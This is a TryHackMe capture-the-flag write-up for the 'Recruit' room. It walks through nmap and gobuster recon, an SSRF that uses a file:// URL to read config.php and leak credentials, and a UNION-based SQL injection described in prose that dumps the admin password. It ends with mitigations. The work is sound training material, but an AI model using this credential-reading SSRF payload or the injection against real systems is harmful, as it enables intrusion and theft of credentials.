# TryHackMe: Recruit — Writeup

- **Room:** Recruit
- **Difficulty:** Easy
- **IP:** `10.128.167.225`
- **My IP:** `192.168.132.149`

## 1. Reconnaissance

I started with a Nmap scan against the target:

```bash
nmap -sV -sC -T4 10.128.167.225
```

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 c3:2a:7c:12:2d:15:39:87:5b:2c:fd:09:15:f1:5c:dc (RSA)
|   256 85:a3:b7:78:10:85:09:61:09:65:08:3a:48:5a:4b:ad (ECDSA)
|_  256 86:4f:7e:ea:30:f3:3e:8e:a7:d7:11:14:13:a1:c4:d3 (ED25519)
53/tcp open  domain  ISC BIND 9.16.1 (Ubuntu Linux)
| dns-nsid:
|_  bind.version: 9.16.1-Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Recruit
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Ubuntu)
```

### Key observations

- **Port 80** hosts a PHP application called **Recruit** (a recruitment platform).
- **Port 53** runs BIND, which could be useful for internal DNS enumeration later.

## 2. Directory enumeration

I enumerated the web server with Gobuster:

```bash
gobuster dir -u http://10.128.167.225 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```
/assets               (Status: 301) [Size: 317] [--> http://10.128.167.225/assets/]
/index.php            (Status: 200) [Size: 1417]
/javascript           (Status: 301) [Size: 321] [--> http://10.128.167.225/javascript/]
/mail                 (Status: 301) [Size: 315] [--> http://10.128.167.225/mail/]
```

The `/mail/` directory exposes a `mail.log` file containing an interesting message:

- A **valid username**: `hr`
- A hint that **credentials are stored in**: `config.php`

## 3. SSRF in file.php

While exploring the application, I discovered `api.php`, which advertises a CV-fetching endpoint:

```
You can fetch a candidate CV using the following endpoint:
/file.php?cv=<URL>
```

The URL is fetched server-side without validation, which is a classic **Server-Side Request Forgery (SSRF)**. I abused it to read local files with the `file://` scheme:

```
http://10.128.167.225/file.php?cv=file:///var/www/html/config.php
```

This leaked the HR credentials from `config.php`:

```php
HR_PASSWORD = 'hrpassword123'
```

Logging in as `hr` with this password gives the first flag:

```
THM{LOGGED_*****}
```

## 4. SQL injection

The candidate name search bar is vulnerable to **SQL injection**. Testing a quote in the search field triggers a database error, confirming the injection point.

Using a UNION-based injection against the `users` table, I was able to dump the admin credentials:

- **Username:** `admin`
- **Password:** `001admin`

Logging into the application as `admin` gives the admin flag:

```
THM{LOGGED_IN_*****}
```

## 5. Conclusion

This room chains three common web vulnerabilities:

1. **Information disclosure:** a publicly readable `/mail/mail.log` leaking a username and a hint about `config.php`.
2. **SSRF:** an unvalidated URL parameter in `file.php` used with `file://` to read `config.php` and recover the HR credentials.
3. **SQL injection:** a injectable search field used to dump the admin credentials from the database.

**Mitigations:** remove mail logs from the web root, validate and restrict server-side URLs against SSRF, and use prepared statements to prevent SQL injection.
